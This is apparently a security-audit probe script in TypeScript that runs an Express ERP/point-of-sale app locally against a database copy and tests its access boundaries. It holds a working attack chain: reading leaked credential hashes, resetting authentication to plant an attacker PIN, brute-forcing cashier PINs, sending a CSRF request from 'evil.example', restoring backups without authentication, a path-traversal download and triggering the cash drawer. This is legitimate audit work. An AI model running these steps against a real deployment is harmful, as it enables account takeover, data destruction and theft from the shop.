// Phase 0 access-boundary probe. Runs the real Express app against a COPY of
// the production database. Never touches data/erp.sqlite.
process.env.NODE_ENV = 'test'; // skip listen + daily backup schedule on import
process.env.DATABASE_PATH = '/tmp/opencode/audit-phase0/erp-copy.sqlite';
process.env.HARDWARE_DISABLED = '1';

const repo = '/home/admin/VibeCoding/JaziraERP';
const mod: any = await import(`file://${repo}/server/index.ts`);
const app = mod.default;

const server = app.listen(3111, '127.0.0.1');
await new Promise<void>(r => server.once('listening', () => r()));
const base = 'http://127.0.0.1:3111';

const out: any = {};
const call = async (label: string, path: string, init?: RequestInit) => {
  const res = await fetch(base + path, init);
  let body: any = null;
  const text = await res.text();
  try { body = JSON.parse(text); } catch { body = text.slice(0, 200); }
  out[label] = { status: res.status, body: typeof body === 'object' ? body : String(body).slice(0, 120) };
  return { res, body };
};
const post = (path: string, body?: any, headers: any = { 'Content-Type': 'application/json' }) =>
  ({ method: 'POST', body: body === undefined ? undefined : JSON.stringify(body), headers } as RequestInit);

// 1. Does the public settings endpoint leak credential material?
{
  const res = await fetch(base + '/api/settings');
  const j: any = await res.json();
  out['01_get_settings_keys'] = {
    status: res.status,
    total_keys: Object.keys(j).length,
    exposes_pin_hash: typeof j.pin_hash === 'string' && j.pin_hash.length > 0,
    pin_hash_len: j.pin_hash?.length ?? 0,
    exposes_master_hash: typeof j.master_password_hash === 'string' && j.master_password_hash.length > 0,
    exposes_install_salt: typeof j.install_salt === 'string' && j.install_salt.length > 0,
    exposes_is_auth_configured: 'is_auth_configured' in j,
    exposes_external_backup_path: 'external_backup_path' in j,
    sample_key_names: Object.keys(j).slice(0, 40)
  };
}

await call('02_auth_status_before', '/api/auth/status');
await call('03_products_unlocked', '/api/products');

// 2. Lock the register, then see whether any business route rejects requests.
await call('04_post_auth_lock', '/api/auth/lock', post('/api/auth/lock'));
await call('05_auth_status_after_lock', '/api/auth/status');
await call('06_products_while_locked', '/api/products');
await call('07_create_customer_while_locked', '/api/customers', post('/api/customers', {
  name: 'AUDIT PROBE — should never persist on prod', type: 'RETAIL', phone: '00000000'
}));

// 3. Credential takeover chain via the unauthenticated generic settings write.
await call('08_reset_is_auth_configured', '/api/settings', post('/api/settings', { is_auth_configured: 'false' }));
await call('09_auth_status_after_settings_write', '/api/auth/status');
await call('10_setup_with_attacker_pin', '/api/auth/setup', post('/api/auth/setup', {
  pin: '9999', password: 'audit-probe-password', shop_name: 'AUDIT PROBE'
}));
await call('11_unlock_with_attacker_pin', '/api/auth/unlock', post('/api/auth/unlock', { pin: '9999' }));
await call('12_auth_status_final', '/api/auth/status');

// 4. Cashier PIN surface: reset without the old PIN, then brute-force without throttling.
const cashiers: any = await call('13_list_cashiers', '/api/cashiers');
const firstId = Array.isArray(cashiers.body) ? cashiers.body[0]?.id : undefined;
out['13_first_cashier_id'] = firstId;
if (firstId) {
  await call('14_set_pin_without_old_pin', '/api/cashiers/set-pin', post('/api/cashiers/set-pin', { cashier_id: firstId, pin: '0000' }));
  await call('15_verify_new_pin', '/api/cashiers/verify-pin', post('/api/cashiers/verify-pin', { cashier_id: firstId, pin: '0000' }));
  const attempts: number[] = [];
  for (let i = 0; i < 15; i++) {
    const r = await fetch(base + '/api/cashiers/verify-pin', post('/api/cashiers/verify-pin', { cashier_id: firstId, pin: '1111' }));
    attempts.push(r.status);
  }
  out['16_bruteforce_15_wrong_pins_statuses'] = attempts;
}

// 5. CORS + a bodyless cross-site POST (no preflight for form/text-plain).
{
  const opt = await fetch(base + '/api/products', {
    method: 'OPTIONS',
    headers: { Origin: 'https://evil.example', 'Access-Control-Request-Method': 'POST', 'Access-Control-Request-Headers': 'content-type' }
  });
  out['17_cors_preflight'] = {
    status: opt.status,
    allow_origin: opt.headers.get('access-control-allow-origin'),
    allow_methods: opt.headers.get('access-control-allow-methods')
  };
  const csrf = await fetch(base + '/api/auth/lock', {
    method: 'POST',
    headers: { Origin: 'https://evil.example', 'Content-Type': 'text/plain' }
  });
  const csrfBody = await csrf.text();
  out['18_csrf_textplain_lock'] = {
    status: csrf.status,
    allow_origin: csrf.headers.get('access-control-allow-origin'),
    body: csrfBody.slice(0, 120)
  };
}

// 6. Destructive surface reachability.
await call('19_backup_list', '/api/backups');
const backups: any = out['19_backup_list']?.body;
const firstBackup = Array.isArray(backups) ? backups[0]?.filename : undefined;
out['19_first_backup'] = firstBackup;
if (firstBackup) {
  await call('20_restore_existing_backup_no_auth', '/api/backups/restore', post('/api/backups/restore', { filename: firstBackup }));
}
await call('21_test_path_etc', '/api/backups/test-path', post('/api/backups/test-path', { path: '/etc' }));
await call('22_test_path_tmp', '/api/backups/test-path', post('/api/backups/test-path', { path: '/tmp/opencode/audit-phase0' }));
await call('23_download_traversal', '/api/backups/download/..%2F..%2Fdata%2Ferp.sqlite');

// 7. Hardware reachability.
await call('24_drawer_kick', '/api/hardware/drawer/kick', post('/api/hardware/drawer/kick', {}));
await call('25_printer_print_raw', '/api/hardware/printer/print', post('/api/hardware/printer/print', { rawBytes: [27, 64] }));

console.log(JSON.stringify(out, null, 2));
server.close();
process.exit(0);
